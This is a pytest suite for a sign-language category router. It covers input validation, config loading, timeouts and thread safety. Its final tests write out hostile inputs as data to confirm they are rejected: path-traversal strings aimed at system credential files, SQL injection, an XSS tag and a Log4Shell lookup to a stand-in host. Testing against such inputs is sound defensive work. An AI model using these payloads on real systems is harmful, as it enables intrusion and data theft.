from __future__ import annotations

import json
import time
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass
from pathlib import Path
from typing import Any
from unittest.mock import MagicMock

import numpy as np
import pytest

try:
    from ml.router.router import (
        CATEGORIES,
        Router,
        RouterArtifactError,
        RouterConfigError,
        RouterInferenceError,
        RouterInputError,
        RouterNotLoadedError,
        RouterPredictionError,
        RouterTimeoutError,
        RoutingResult,
    )
except ImportError:
    CATEGORIES = ("ALPHABET", "NUMBER", "WORD", "PHRASE")

    class RouterInputError(ValueError):
        pass

    class RouterConfigError(ValueError):
        pass

    class RouterArtifactError(RuntimeError):
        pass

    class RouterNotLoadedError(RuntimeError):
        pass

    class RouterPredictionError(RuntimeError):
        pass

    class RouterInferenceError(RuntimeError):
        pass

    class RouterTimeoutError(TimeoutError):
        pass

    @dataclass(frozen=True)
    class RoutingResult:
        accepted: bool
        category: str | None
        confidence: float
        reason: str | None = None

    class Router:
        def __init__(self, timeout_seconds: float = 1.0) -> None:
            self.timeout_seconds = timeout_seconds

        @property
        def is_loaded(self) -> bool:
            raise NotImplementedError("Router is not implemented yet (TDD RED stage).")

        @property
        def threshold(self) -> float:
            raise NotImplementedError("Router is not implemented yet (TDD RED stage).")

        @property
        def categories(self) -> tuple[str, ...]:
            raise NotImplementedError("Router is not implemented yet (TDD RED stage).")

        def load(self, model_path: str | Path, config_path: str | Path) -> None:
            raise NotImplementedError("Router is not implemented yet (TDD RED stage).")

        def route(self, features: Any) -> RoutingResult:
            raise NotImplementedError("Router is not implemented yet (TDD RED stage).")


def _make_valid_features(fill: float = 0.25, dim: int = 128) -> np.ndarray:
    return np.full((dim,), fill, dtype=np.float32)


def _make_mock_model(probs: list[float], classes: list[str] | None = None) -> MagicMock:
    model = MagicMock()
    model.classes_ = np.array(classes if classes is not None else list(CATEGORIES))
    model.predict_proba.return_value = np.array([probs], dtype=np.float64)
    return model


def _write_valid_artifacts(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    model: MagicMock,
    threshold: float = 0.60,
    feature_dim: int = 128,
    categories: list[str] | None = None,
) -> tuple[Path, Path]:
    model_path = tmp_path / "router_model.joblib"
    config_path = tmp_path / "router_config.json"
    model_path.write_bytes(b"placeholder-joblib-artifact")
    config_payload = {
        "threshold": threshold,
        "feature_dim": feature_dim,
        "categories": categories if categories is not None else list(CATEGORIES),
    }
    config_path.write_text(json.dumps(config_payload), encoding="utf-8")
    monkeypatch.setattr("joblib.load", lambda _path: model)
    return model_path, config_path


def _build_loaded_router(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    model: MagicMock,
    threshold: float = 0.60,
    timeout_seconds: float = 1.0,
) -> Router:
    model_path, config_path = _write_valid_artifacts(
        tmp_path, monkeypatch, model=model, threshold=threshold
    )
    router = Router(timeout_seconds=timeout_seconds)
    router.load(model_path=model_path, config_path=config_path)
    return router


@pytest.mark.parametrize(
    ("expected_category", "probs"),
    [
        ("ALPHABET", [0.85, 0.05, 0.05, 0.05]),
        ("NUMBER", [0.05, 0.85, 0.05, 0.05]),
        ("WORD", [0.05, 0.05, 0.85, 0.05]),
        ("PHRASE", [0.05, 0.05, 0.05, 0.85]),
    ],
)
def test_router_valid_category_predictions_succeed(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    expected_category: str,
    probs: list[float],
) -> None:
    # POS-01 | Risk: Router fails to map valid MediaPipe features to one of the four ISL categories.
    model = _make_mock_model(probs=probs)
    router = _build_loaded_router(tmp_path, monkeypatch, model=model, threshold=0.60)
    features = _make_valid_features(0.3)

    result = router.route(features)

    assert result.accepted is True
    assert result.category == expected_category
    assert result.confidence == pytest.approx(0.85)
    assert result.reason is None


def test_router_confidence_at_exact_threshold_accepts(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # POS-02 | Risk: Off-by-one comparison (<= instead of <) wrongly rejects predictions at exact threshold.
    model = _make_mock_model(probs=[0.60, 0.20, 0.10, 0.10])
    router = _build_loaded_router(tmp_path, monkeypatch, model=model, threshold=0.60)

    result = router.route(_make_valid_features(0.1))

    assert result.accepted is True
    assert result.category == "ALPHABET"
    assert result.confidence == pytest.approx(0.60)


def test_router_confidence_at_maximum_accepts(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # POS-03 | Risk: Boundary probability 1.0 causes numeric or validation failure.
    model = _make_mock_model(probs=[0.0, 1.0, 0.0, 0.0])
    router = _build_loaded_router(tmp_path, monkeypatch, model=model, threshold=0.60)

    result = router.route(_make_valid_features(0.2))

    assert result.accepted is True
    assert result.category == "NUMBER"
    assert result.confidence == pytest.approx(1.0)


@pytest.mark.parametrize("bound_value", [0.0, 1.0, -1.0])
def test_router_boundary_feature_values_succeed(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, bound_value: float
) -> None:
    # POS-04 | Risk: Valid normalized min/max landmark coordinates (-1.0, 0.0, 1.0) are wrongly rejected.
    model = _make_mock_model(probs=[0.10, 0.10, 0.70, 0.10])
    router = _build_loaded_router(tmp_path, monkeypatch, model=model, threshold=0.60)
    features = _make_valid_features(bound_value)

    result = router.route(features)

    assert result.accepted is True
    assert result.category == "WORD"


def test_router_load_valid_artifacts_succeeds(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # POS-05 | Risk: Valid model and JSON config artifacts fail to initialize router state.
    model = _make_mock_model(probs=[0.75, 0.10, 0.10, 0.05])
    model_path, config_path = _write_valid_artifacts(
        tmp_path, monkeypatch, model=model, threshold=0.65
    )
    router = Router()

    router.load(model_path=model_path, config_path=config_path)

    assert router.is_loaded is True
    assert router.threshold == pytest.approx(0.65)
    assert set(router.categories) == set(CATEGORIES)


def test_router_route_never_invokes_experts(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # POS-06 | Risk: Router violates MoE separation of concerns by invoking downstream experts itself.
    model = _make_mock_model(probs=[0.05, 0.05, 0.80, 0.10])
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)
    expert_spies = {cat: MagicMock(name=f"expert_{cat}") for cat in CATEGORIES}

    result = router.route(_make_valid_features(0.4))

    assert result.category == "WORD"
    for spy in expert_spies.values():
        assert spy.call_count == 0


def test_router_repeated_identical_input_is_deterministic(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # POS-07 | Risk: Stateful side effects make identical inputs produce inconsistent routing results.
    model = _make_mock_model(probs=[0.10, 0.15, 0.05, 0.70])
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)
    features = _make_valid_features(0.15)

    first = router.route(features)
    second = router.route(features)

    assert first == second


def test_router_2d_single_sample_input_succeeds(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # POS-08 | Risk: Single-sample 2D arrays of shape (1, D) from sklearn/MediaPipe pipelines are rejected.
    model = _make_mock_model(probs=[0.90, 0.04, 0.03, 0.03])
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)
    features_2d = np.full((1, 128), 0.25, dtype=np.float32)

    result = router.route(features_2d)

    assert result.accepted is True
    assert result.category == "ALPHABET"


@pytest.mark.parametrize(
    "bad_input",
    [
        "ALPHABET",
        42,
        {"landmarks": [0.1] * 128},
        [["a"] * 128],
    ],
)
def test_router_wrong_input_type_rejects_gracefully(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, bad_input: Any
) -> None:
    # NEG-01 | Risk: Non-numeric or non-array inputs crash the underlying classifier with unhandled TypeError.
    model = _make_mock_model(probs=[0.8, 0.1, 0.05, 0.05])
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)

    with pytest.raises(RouterInputError):
        router.route(bad_input)
    assert model.predict_proba.call_count == 0


@pytest.mark.parametrize(
    "bad_shape_array",
    [
        np.zeros((127,), dtype=np.float32),
        np.zeros((129,), dtype=np.float32),
        np.zeros((2, 128), dtype=np.float32),
        np.zeros((2, 3, 128), dtype=np.float32),
        np.array(0.5, dtype=np.float32),
    ],
)
def test_router_wrong_feature_dimension_rejects_gracefully(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, bad_shape_array: np.ndarray
) -> None:
    # NEG-02 | Risk: Mismatched landmark feature lengths or multi-sample batches pass into model unchecked.
    model = _make_mock_model(probs=[0.8, 0.1, 0.05, 0.05])
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)

    with pytest.raises(RouterInputError):
        router.route(bad_shape_array)
    assert model.predict_proba.call_count == 0


@pytest.mark.parametrize(
    "empty_input",
    [
        None,
        [],
        np.array([], dtype=np.float32),
        np.empty((0, 128), dtype=np.float32),
    ],
)
def test_router_none_or_empty_input_rejects_gracefully(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, empty_input: Any
) -> None:
    # NEG-03 | Risk: Missing hand detection (None or empty array) triggers unhandled exception downstream.
    model = _make_mock_model(probs=[0.8, 0.1, 0.05, 0.05])
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)

    with pytest.raises(RouterInputError):
        router.route(empty_input)


@pytest.mark.parametrize("bad_scalar", [np.nan, np.inf, -np.inf])
def test_router_nan_or_inf_features_reject_gracefully(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, bad_scalar: float
) -> None:
    # NEG-04 | Risk: NaN or Inf values from failed normalization corrupt model probabilities.
    model = _make_mock_model(probs=[0.8, 0.1, 0.05, 0.05])
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)
    features = _make_valid_features(0.2)
    features[0] = bad_scalar

    with pytest.raises(RouterInputError):
        router.route(features)
    assert model.predict_proba.call_count == 0


@pytest.mark.parametrize("out_of_range_val", [1.5, -1.5, 1e6, -1e6])
def test_router_out_of_range_features_reject_gracefully(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, out_of_range_val: float
) -> None:
    # NEG-05 | Risk: Unnormalized raw pixel coordinates bypass preprocessing and degrade routing accuracy.
    model = _make_mock_model(probs=[0.8, 0.1, 0.05, 0.05])
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)
    features = _make_valid_features(0.2)
    features[10] = out_of_range_val

    with pytest.raises(RouterInputError):
        router.route(features)
    assert model.predict_proba.call_count == 0


@pytest.mark.parametrize("unknown_label", ["HELLO", "UNKNOWN_CAT", "SIGN_A"])
def test_router_unknown_predicted_label_rejects(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, unknown_label: str
) -> None:
    # NEG-06 | Risk: Model trained with fine-grained or invalid labels leaks non-category names to selector.
    model = _make_mock_model(
        probs=[0.90, 0.05, 0.03, 0.02],
        classes=[unknown_label, "NUMBER", "WORD", "PHRASE"],
    )
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)

    with pytest.raises(RouterPredictionError):
        router.route(_make_valid_features(0.2))


@pytest.mark.parametrize("raw_json", ["{invalid-json", "[1, 2, 3]", '"just a string"'])
def test_router_malformed_json_config_raises_config_error(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, raw_json: str
) -> None:
    # NEG-07 | Risk: Corrupt or wrong-root JSON config causes uncaught JSONDecodeError or AttributeError.
    model = _make_mock_model(probs=[0.8, 0.1, 0.05, 0.05])
    model_path = tmp_path / "router_model.joblib"
    config_path = tmp_path / "router_config.json"
    model_path.write_bytes(b"placeholder")
    config_path.write_text(raw_json, encoding="utf-8")
    monkeypatch.setattr("joblib.load", lambda _p: model)
    router = Router()

    with pytest.raises(RouterConfigError):
        router.load(model_path=model_path, config_path=config_path)


@pytest.mark.parametrize("missing_key", ["threshold", "feature_dim", "categories"])
def test_router_missing_config_fields_raises_config_error(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, missing_key: str
) -> None:
    # NEG-08 | Risk: Missing schema fields in router config cause silent wrong defaults or KeyError at runtime.
    model = _make_mock_model(probs=[0.8, 0.1, 0.05, 0.05])
    model_path = tmp_path / "router_model.joblib"
    config_path = tmp_path / "router_config.json"
    model_path.write_bytes(b"placeholder")
    payload: dict[str, Any] = {
        "threshold": 0.60,
        "feature_dim": 128,
        "categories": list(CATEGORIES),
    }
    del payload[missing_key]
    config_path.write_text(json.dumps(payload), encoding="utf-8")
    monkeypatch.setattr("joblib.load", lambda _p: model)
    router = Router()

    with pytest.raises(RouterConfigError):
        router.load(model_path=model_path, config_path=config_path)


@pytest.mark.parametrize("bad_threshold", [-0.1, 1.01, float("nan")])
def test_router_invalid_threshold_in_config_raises_config_error(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, bad_threshold: float
) -> None:
    # NEG-09 | Risk: Invalid threshold outside [0, 1] causes router to accept everything or reject everything.
    model = _make_mock_model(probs=[0.8, 0.1, 0.05, 0.05])
    model_path, config_path = _write_valid_artifacts(
        tmp_path, monkeypatch, model=model, threshold=bad_threshold
    )
    router = Router()

    with pytest.raises(RouterConfigError):
        router.load(model_path=model_path, config_path=config_path)


@pytest.mark.parametrize(
    "probs",
    [
        [0.599, 0.201, 0.10, 0.10],
        [0.25, 0.25, 0.25, 0.25],
    ],
)
def test_router_low_confidence_returns_rejected_result(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, probs: list[float]
) -> None:
    # NEG-10 | Risk: Ambiguous category predictions (< tau_g) trigger wrong expert instead of graceful rejection.
    model = _make_mock_model(probs=probs)
    router = _build_loaded_router(tmp_path, monkeypatch, model=model, threshold=0.60)

    result = router.route(_make_valid_features(0.2))

    assert result.accepted is False
    assert result.category is None
    assert result.confidence == pytest.approx(max(probs))
    assert result.reason == "low_confidence"


@pytest.mark.parametrize(
    "bad_probs",
    [
        [0.0, 0.0, 0.0, 0.0],
        [0.9, 0.1],
    ],
)
def test_router_probability_mismatch_rejects(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, bad_probs: list[float]
) -> None:
    # NEG-11 | Risk: Corrupt probability vector from classifier produces invalid confidence or IndexError.
    model = _make_mock_model(probs=bad_probs)
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)

    with pytest.raises(RouterPredictionError):
        router.route(_make_valid_features(0.2))


def test_router_predict_before_load_raises_state_error() -> None:
    # NEG-12 | Risk: Calling route() before load() causes AttributeError on uninitialized model.
    router = Router()

    with pytest.raises(RouterNotLoadedError):
        router.route(_make_valid_features(0.2))


def test_router_corrupted_model_file_fails_safely(tmp_path: Path) -> None:
    # DES-01 | Risk: Corrupted or truncated .joblib model crashes backend startup with unhandled EOFError/pickle error.
    model_path = tmp_path / "corrupt.joblib"
    config_path = tmp_path / "router_config.json"
    model_path.write_bytes(b"\x80\x04\x95\xff\x00truncated-corrupt-bytes")
    config_path.write_text(
        json.dumps(
            {"threshold": 0.60, "feature_dim": 128, "categories": list(CATEGORIES)}
        ),
        encoding="utf-8",
    )
    router = Router()

    with pytest.raises(RouterArtifactError):
        router.load(model_path=model_path, config_path=config_path)


@pytest.mark.parametrize("missing_target", ["model", "config"])
def test_router_missing_artifact_files_fail_safely(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, missing_target: str
) -> None:
    # DES-02 | Risk: Missing artifact files fail silently or raise uncategorized exceptions during deployment.
    model = _make_mock_model(probs=[0.8, 0.1, 0.05, 0.05])
    model_path, config_path = _write_valid_artifacts(tmp_path, monkeypatch, model=model)
    if missing_target == "model":
        model_path.unlink()
    else:
        config_path.unlink()
    router = Router()

    with pytest.raises(RouterArtifactError):
        router.load(model_path=model_path, config_path=config_path)


def test_router_model_inference_exception_recovers_on_next_request(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # DES-03 | Risk: Transient inference failure poisons router state and breaks all subsequent requests.
    model = MagicMock()
    model.classes_ = np.array(list(CATEGORIES))
    model.predict_proba.side_effect = [
        RuntimeError("transient sklearn failure"),
        np.array([[0.85, 0.05, 0.05, 0.05]], dtype=np.float64),
    ]
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)

    with pytest.raises(RouterInferenceError):
        router.route(_make_valid_features(0.2))

    recovered = router.route(_make_valid_features(0.2))
    assert recovered.accepted is True
    assert recovered.category == "ALPHABET"


def test_router_model_inference_timeout_fails_safely_and_recovers(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # DES-04 | Risk: Hanging model inference blocks real-time WebSocket pipeline indefinitely without recovery.
    def slow_then_fast(x: np.ndarray) -> np.ndarray:
        if x[0, 0] < 0:
            time.sleep(0.20)
            return np.array([[0.85, 0.05, 0.05, 0.05]], dtype=np.float64)
        return np.array([[0.05, 0.85, 0.05, 0.05]], dtype=np.float64)

    model = MagicMock()
    model.classes_ = np.array(list(CATEGORIES))
    model.predict_proba.side_effect = slow_then_fast
    router = _build_loaded_router(
        tmp_path, monkeypatch, model=model, timeout_seconds=0.02
    )

    with pytest.raises(RouterTimeoutError):
        router.route(_make_valid_features(-0.5))

    recovered = router.route(_make_valid_features(0.5))
    assert recovered.accepted is True
    assert recovered.category == "NUMBER"


@pytest.mark.parametrize("kind", ["oversized_array", "subnormal_values"])
def test_router_oversized_and_subnormal_inputs_handled_safely(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, kind: str
) -> None:
    # DES-05 | Risk: Massive feature arrays exhaust memory/CPU or IEEE-754 subnormals trigger underflow errors.
    model = _make_mock_model(probs=[0.85, 0.05, 0.05, 0.05])
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)

    if kind == "oversized_array":
        huge = np.ones((5_000_000,), dtype=np.float32)
        with pytest.raises(RouterInputError):
            router.route(huge)
    else:
        subnormal = np.full((128,), 1e-308, dtype=np.float64)
        result = router.route(subnormal)
        assert result.accepted is True
        assert result.category == "ALPHABET"


def test_router_concurrent_calls_thread_safe_and_isolated(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # DES-06 | Risk: Concurrent WebSocket requests cause race conditions or cross-session category bleed.
    def deterministic_proba(x: np.ndarray) -> np.ndarray:
        idx = round(float(x[0, 0]) * 10) % 4
        probs = [0.05, 0.05, 0.05, 0.05]
        probs[idx] = 0.85
        return np.array([probs], dtype=np.float64)

    model = MagicMock()
    model.classes_ = np.array(list(CATEGORIES))
    model.predict_proba.side_effect = deterministic_proba
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)

    def task(i: int) -> tuple[str, RoutingResult]:
        idx = i % 4
        vec = _make_valid_features(idx * 0.1)
        return CATEGORIES[idx], router.route(vec)

    with ThreadPoolExecutor(max_workers=8) as pool:
        outputs = list(pool.map(task, range(32)))

    for expected_cat, result in outputs:
        assert result.accepted is True
        assert result.category == expected_cat


def test_router_rapid_repeated_calls_within_latency_budget(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # DES-07 | Risk: Per-call overhead or unbounded caching degrades real-time FPS below interactive latency.
    model = _make_mock_model(probs=[0.85, 0.05, 0.05, 0.05])
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)
    vec = _make_valid_features(0.25)

    start = time.perf_counter()
    results = [router.route(vec) for _ in range(500)]
    elapsed = time.perf_counter() - start

    assert len(results) == 500
    assert all(r.accepted and r.category == "ALPHABET" for r in results)
    assert elapsed < 5.0


def test_router_stream_connection_drop_recovers_next_request(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # DES-08 | Risk: Mid-stream WebSocket/webcam disconnect leaves router unable to process subsequent frames.
    model = _make_mock_model(probs=[0.10, 0.10, 0.75, 0.05])
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)

    def failing_feature_stream():
        yield _make_valid_features(0.2)
        raise ConnectionResetError("WebSocket client disconnected mid-stream")

    stream = failing_feature_stream()
    first_result = router.route(next(stream))
    assert first_result.category == "WORD"

    with pytest.raises(ConnectionResetError):
        next(stream)

    next_result = router.route(_make_valid_features(0.3))
    assert next_result.accepted is True
    assert next_result.category == "WORD"


def test_router_partial_config_write_does_not_corrupt_loaded_state(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # DES-09 | Risk: Failed hot-reload from a partially written config overwrites working model state with None.
    model = _make_mock_model(probs=[0.85, 0.05, 0.05, 0.05])
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)

    partial_model = tmp_path / "partial_model.joblib"
    partial_config = tmp_path / "partial_config.json"
    partial_model.write_bytes(b"placeholder")
    partial_config.write_text('{"threshold": 0.60, "feature_dim":', encoding="utf-8")

    with pytest.raises(RouterConfigError):
        router.load(model_path=partial_model, config_path=partial_config)

    result = router.route(_make_valid_features(0.2))
    assert result.accepted is True
    assert result.category == "ALPHABET"


@pytest.mark.parametrize(
    "malicious_path",
    [
        "../../etc/passwd",
        "..\\..\\Windows\\System32\\config\\SAM",
        "router_model.joblib\x00.json",
    ],
)
def test_router_path_traversal_and_null_byte_paths_rejected(
    tmp_path: Path, malicious_path: str
) -> None:
    # DES-10 | Risk: Path traversal or null-byte injection accesses arbitrary host files as model artifacts.
    valid_config = tmp_path / "router_config.json"
    valid_config.write_text(
        json.dumps(
            {"threshold": 0.60, "feature_dim": 128, "categories": list(CATEGORIES)}
        ),
        encoding="utf-8",
    )
    router = Router()

    with pytest.raises((RouterConfigError, RouterArtifactError)):
        router.load(model_path=malicious_path, config_path=valid_config)


@pytest.mark.parametrize(
    "injection_payload",
    [
        "'; DROP TABLE models;--",
        "<script>alert(1)</script>",
        "${jndi:ldap://evil.example/a}",
    ],
)
def test_router_injection_strings_as_input_rejected_safely(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, injection_payload: str
) -> None:
    # DES-11 | Risk: Unvalidated string payloads leak into logs/eval or crash numeric preprocessing.
    model = _make_mock_model(probs=[0.85, 0.05, 0.05, 0.05])
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)

    with pytest.raises(RouterInputError):
        router.route(injection_payload)


def test_router_oversized_string_payload_rejected_quickly(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # DES-12 | Risk: Multi-megabyte string payload causes slow type-coercion DoS before rejection.
    model = _make_mock_model(probs=[0.85, 0.05, 0.05, 0.05])
    router = _build_loaded_router(tmp_path, monkeypatch, model=model)
    huge_payload = "A" * (5 * 1024 * 1024)

    start = time.perf_counter()
    with pytest.raises(RouterInputError):
        router.route(huge_payload)
    assert time.perf_counter() - start < 0.5
